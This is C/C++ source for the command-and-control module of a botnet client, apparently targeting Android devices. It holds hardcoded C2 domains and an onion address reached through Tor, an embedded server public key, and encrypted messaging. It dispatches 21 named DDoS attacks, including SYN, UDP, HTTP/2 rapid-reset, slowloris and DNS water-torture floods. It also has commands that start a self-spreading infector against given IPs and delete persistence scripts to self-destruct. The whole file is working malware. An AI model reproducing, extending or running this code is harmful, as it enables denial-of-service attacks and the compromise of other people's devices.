#include <sys/syscall.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <pthread.h>
#include <time.h>
#include <netdb.h>
#include "../include/crypto.h"
#include "../include/obfusheader.h"

extern "C" int TcpFlood(const char *Host, int Port, int Duration);
extern "C" int UdpFlood(const char *Host, int Port, int Duration);
extern "C" int SynFlood(const char *Host, int Port, int Duration);
extern "C" int AckFlood(const char *Host, int Port, int Duration);
extern "C" int IcmpFlood(const char *Host, int Port, int Duration);
extern "C" int Vsel(const char *Host, int Port, int Duration);
extern "C" int UdpPps(const char *Host, int Port, int Duration);
extern "C" int OvhFlood(const char *Host, int Port, int Duration);
extern "C" int FivemFlood(const char *Host, int Port, int Duration);
extern "C" int Ts3Flood(const char *Host, int Port, int Duration);
extern "C" int HomeHold(const char *Host, int Port, int Duration);
extern "C" int MinecraftPing(const char *Host, int Port, int Duration);
extern "C" int RstFlood(const char *Host, int Port, int Duration);
extern "C" int H2RapidReset(const char *Host, int Port, int Duration);
extern "C" int TlsFlood(const char *Host, int Port, int Duration);
extern "C" int SlowLoris(const char *Host, int Port, int Duration);
extern "C" int GreFlood(const char *Host, int Port, int Duration);
extern "C" int BypassHttp(const char *Host, int Port, int Duration);
extern "C" int StompFlood(const char *Host, int Port, int Duration);
extern "C" int DnsWaterTorture(const char *Host, int Port, int Duration);
extern "C" int Emulator(const char *Host, int Port, int Duration);

static uint8_t GServerPk[32] = {
	0xcd,0x20,0xfe,0x1a,0xbc,0xd8,0x9d,0x39,
	0x9a,0xd1,0x26,0x59,0x93,0x5b,0x45,0x06,
	0xdd,0x4a,0x18,0xb9,0xb2,0x8c,0x6f,0x6b,
	0x93,0x13,0xcc,0x24,0x70,0xe1,0xe1,0x34
};

static const uint16_t C2Port = 6777;

struct CmdEnt { const char *Name; int (*Fn)(const char *, int, int); };

static const CmdEnt GCmds[] = {
    {"tcpflood",      TcpFlood},
    {"udpflood",      UdpFlood},
    {"synflood",      SynFlood},
    {"ackflood",      AckFlood},
    {"icmpflood",     IcmpFlood},
    {"vsel",          Vsel},
    {"udppps",        UdpPps},
    {"ovhflood",      OvhFlood},
    {"fivemflood",    FivemFlood},
    {"ts3flood",      Ts3Flood},
    {"homehold",      HomeHold},
    {"minecraftping", MinecraftPing},
    {"rstflood",      RstFlood},
    {"h2rapidreset",  H2RapidReset},
    {"tlsflood",      TlsFlood},
    {"slowloris",       SlowLoris},
    {"greflood",        GreFlood},
    {"bypasshttp",      BypassHttp},
    {"stompflood",      StompFlood},
    {"dnswatertorture", DnsWaterTorture},
    {"emulator",        Emulator},
};
static const int GNCmds = sizeof(GCmds) / sizeof(GCmds[0]);

static inline int Jitter(void) {
	static uint32_t Js = 0xCAFE;
	Js ^= Js << 13; Js ^= Js >> 17; Js ^= Js << 5;
	return 3000 + (int)(Js % 7000);
}

struct C2Endpoint { const char *Host; int IsOnion; };

static const C2Endpoint GC2List[] = {
	{"diddy.duckdns.org",              0},
	{"c2node1.duckdns.org",            0},
	{"c2node2.duckdns.org",            0},
	{"xpress0bcn23f5ap7.onion",        1},
	{0, 0},
};

static int Socks5Connect(const char *Host, int Port, const char *ProxyIp, int ProxyPort) {
	struct sockaddr_in Pa = {0};
	Pa.sin_family = AF_INET; Pa.sin_port = htons(ProxyPort);
	inet_pton(AF_INET, ProxyIp, &Pa.sin_addr);
	int Fd = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
	if (Fd < 0) return -1;
	if (syscall(SYS_connect, Fd, (struct sockaddr *)&Pa, sizeof(Pa)) < 0) { syscall(SYS_close, Fd); return -1; }
	uint8_t Greet[] = {0x05, 0x01, 0x00};
	if (syscall(SYS_write, Fd, Greet, 3) != 3) { syscall(SYS_close, Fd); return -1; }
	uint8_t Resp[2];
	if (syscall(SYS_read, Fd, Resp, 2) != 2 || Resp[0] != 0x05 || Resp[1] != 0x00) { syscall(SYS_close, Fd); return -1; }
	int Hl = 0; while (Host[Hl]) Hl++;
	uint8_t Req[512];
	Req[0]=0x05;Req[1]=0x01;Req[2]=0x00;Req[3]=0x03;Req[4]=(uint8_t)Hl;
	memcpy(Req+5, Host, Hl); Req[5+Hl]=(Port>>8)&0xff; Req[6+Hl]=Port&0xff;
	if (syscall(SYS_write, Fd, Req, 7+Hl) != 7+Hl) { syscall(SYS_close, Fd); return -1; }
	uint8_t Reply[10];
	if (syscall(SYS_read, Fd, Reply, 10) != 10 || Reply[1] != 0x00) { syscall(SYS_close, Fd); return -1; }
	return Fd;
}

static int ResolveHost(const char *Host, struct in_addr *Out) {
	if (inet_pton(AF_INET, Host, Out) == 1) return 0;
	struct addrinfo Hints = {0}, *Res = 0;
	Hints.ai_family = AF_INET; Hints.ai_socktype = SOCK_STREAM;
	int R = getaddrinfo(Host, 0, &Hints, &Res);
	if (R != 0 || !Res) return -1;
	memcpy(Out, &((struct sockaddr_in *)Res->ai_addr)->sin_addr, sizeof(*Out));
	freeaddrinfo(Res);
	return 0;
}

static int ConnectToC2(const C2Endpoint *Ep, struct sockaddr_in *OutAddr) {
	if (Ep->IsOnion) {
		int Fd = Socks5Connect(Ep->Host, C2Port, "127.0.0.1", 9050);
		if (Fd < 0) return -1;
		return Fd;
	}
	struct in_addr Resolved;
	if (ResolveHost(Ep->Host, &Resolved) != 0) return -1;
	struct sockaddr_in Sa = {0};
	Sa.sin_family = AF_INET; Sa.sin_port = htons(C2Port); Sa.sin_addr = Resolved;
	int Fd = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
	if (Fd < 0) return -1;
	if (syscall(SYS_connect, Fd, (struct sockaddr *)&Sa, sizeof(Sa)) < 0) { syscall(SYS_close, Fd); return -1; }
	if (OutAddr) memcpy(OutAddr, &Sa, sizeof(Sa));
	return Fd;
}

static int ZxWriteEnc(int Fd, const void *Buf, int Len, struct crypto_session *Sess) {
	uint8_t Plain[1024], Cipher[1024+16];
	if (Len > 1008) Len = 1008;
	uint16_t NL = htons((uint16_t)Len);
	memcpy(Plain, &NL, 2); memcpy(Plain+2, Buf, Len);
	uint8_t Tag[16];
	crypto_aead_seal(Cipher, Tag, Plain, Len+2, 0, 0, Sess);
	if (syscall(SYS_write, Fd, Cipher, Len+2) != Len+2) return -1;
	if (syscall(SYS_write, Fd, Tag, 16) != 16) return -1;
	return 0;
}

static int ZxReadDec(int Fd, uint8_t *Out, int *OutLen, struct crypto_session *Sess) {
	uint8_t Hdr[2];
	long R = syscall(SYS_read, Fd, Hdr, 2);
	if (R <= 0) return -1;
	uint16_t PL = ntohs(*(uint16_t *)Hdr);
	if (PL < 2 || PL > 1008) return -1;
	uint8_t Cipher[1024], Tag[16];
	R = syscall(SYS_read, Fd, Cipher, PL);
	if (R != PL) return -1;
	R = syscall(SYS_read, Fd, Tag, 16);
	if (R != 16) return -1;
	uint8_t Plain[1024];
	if (crypto_aead_open(Plain, Cipher, PL, Tag, 0, 0, Sess) != 0) return -1;
	memcpy(Out, Plain+2, PL-2);
	*OutLen = PL-2;
	return 0;
}

static void NextToken(char **S, char **Tok) {
	while (**S == ' ' || **S == '\t' || **S == '\n' || **S == '\r') (*S)++;
	*Tok = *S;
	while (**S && **S != ' ' && **S != '\t' && **S != '\n' && **S != '\r') (*S)++;
	if (**S) { **S = '\0'; (*S)++; }
}

static int Stoi(const char *S) {
	int V = 0;
	while (*S >= '0' && *S <= '9') { V = V * 10 + (*S - '0'); S++; }
	return V;
}

struct ThreadArg {
	int (*Fn)(const char *, int, int);
	char Host[256];
	int Port;
	int Duration;
};

static void *ThreadWrapper(void *Arg) {
	struct ThreadArg *Ta = (struct ThreadArg *)Arg;
	Ta->Fn(Ta->Host, Ta->Port, Ta->Duration);
	free(Ta);
	return 0;
}

extern "C" void HandleConnection(void) {
	int C2Idx = 0;
	for (;;) {
		const C2Endpoint *Ep = &GC2List[C2Idx];
		if (!Ep->Host) { C2Idx = 0; continue; }
		int S = ConnectToC2(Ep, 0);
		if (S < 0) { C2Idx++; struct timespec Ts = {5, 0}; syscall(SYS_nanosleep, &Ts, 0); continue; }
		struct crypto_session Sess;
		int R = crypto_handshake_client(&Sess, S, GServerPk);
		if (R != 0) { syscall(SYS_close, S); C2Idx++; int Ms = Jitter(); struct timespec Ts = {Ms / 1000, (Ms % 1000) * 1000000L}; syscall(SYS_nanosleep, &Ts, 0); continue; }

		extern volatile int GSpreaderActive;
		extern void SpreaderInfectIp(uint32_t Ip, const char *SelfPath);

		for (;;) {
			uint8_t Buf[1024]; int Len = 0;
			if (ZxReadDec(S, Buf, &Len, &Sess) != 0) break;
			Buf[Len] = '\0';

			if (strcmp((char *)Buf, "kill 0.0.0.0 0 0") == 0) {
				ZxWriteEnc(S, "KILL", 4, &Sess);
				syscall(SYS_close, S);
				for (const char **P = (const char *[]){
					"/data/local/tmp/systemflingerdaemonmanager",
					"/data/local/tmp/.systemflinger",
					"/data/adb/xpress0d",
					"/data/adb/service.d/initd_system.sh",
					"/data/adb/service.d/watchdog_xp0.sh",
					"/data/adb/post-fs-data.d/system_check.sh",
					0}; *P; P++)
					syscall(SYS_unlinkat, AT_FDCWD, *P, 0);
				_exit(0);
			}
			if (strcmp((char *)Buf, "spreader on") == 0) { GSpreaderActive = 1; ZxWriteEnc(S, "OK", 2, &Sess); continue; }
			if (strcmp((char *)Buf, "spreader off") == 0) { GSpreaderActive = 0; ZxWriteEnc(S, "OK", 2, &Sess); continue; }
			if (strncmp((char *)Buf, "targetip ", 9) == 0) {
				char IpStr[64]={0};
				for (int Ci = 9; Ci < Len && Ci < 72; Ci++) IpStr[Ci-9] = Buf[Ci];
				struct in_addr Ia;
				if (inet_pton(AF_INET, IpStr, &Ia) == 1) {
					SpreaderInfectIp(Ia.s_addr, "/data/local/tmp/systemflingerdaemonmanager");
					ZxWriteEnc(S, "OK", 2, &Sess);
				} else { ZxWriteEnc(S, "BAD_IP", 6, &Sess); }
				continue;
			}

			char *P = (char *)Buf;
			char *Act=0, *H=0, *PStr=0, *TStr=0;
			NextToken(&P, &Act); NextToken(&P, &H); NextToken(&P, &PStr); NextToken(&P, &TStr);
			if (!Act || !H || !PStr || !TStr || !Act[0] || !H[0] || !PStr[0] || !TStr[0]) {
				ZxWriteEnc(S, "PARSE_ERR", 9, &Sess); continue;
			}
			int Port = Stoi(PStr), Duration = Stoi(TStr);
			bool Dispatched = false;
			for (int I = 0; I < GNCmds; I++) {
				if (strcmp(Act, GCmds[I].Name) == 0) {
					struct ThreadArg *Ta = (struct ThreadArg *)malloc(sizeof(struct ThreadArg));
					if (!Ta) continue;
					Ta->Fn = GCmds[I].Fn;
					int Hl = 0; while (H[Hl] && Hl < 255) { Ta->Host[Hl] = H[Hl]; Hl++; }
					Ta->Host[Hl] = '\0'; Ta->Port = Port; Ta->Duration = Duration;
					pthread_t Tid;
					pthread_create(&Tid, 0, ThreadWrapper, Ta);
					pthread_detach(Tid);
					Dispatched = true;
					break;
				}
			}
			if (Dispatched) ZxWriteEnc(S, "OK", 2, &Sess);
			else ZxWriteEnc(S, "UNKNOWN_CMD", 11, &Sess);
			memset(Buf, 0, sizeof(Buf));
		}
		syscall(SYS_close, S);
		C2Idx++;
		int Ms = Jitter();
		struct timespec Ts = {Ms / 1000, (Ms % 1000) * 1000000L};
		syscall(SYS_nanosleep, &Ts, 0);
	}
}
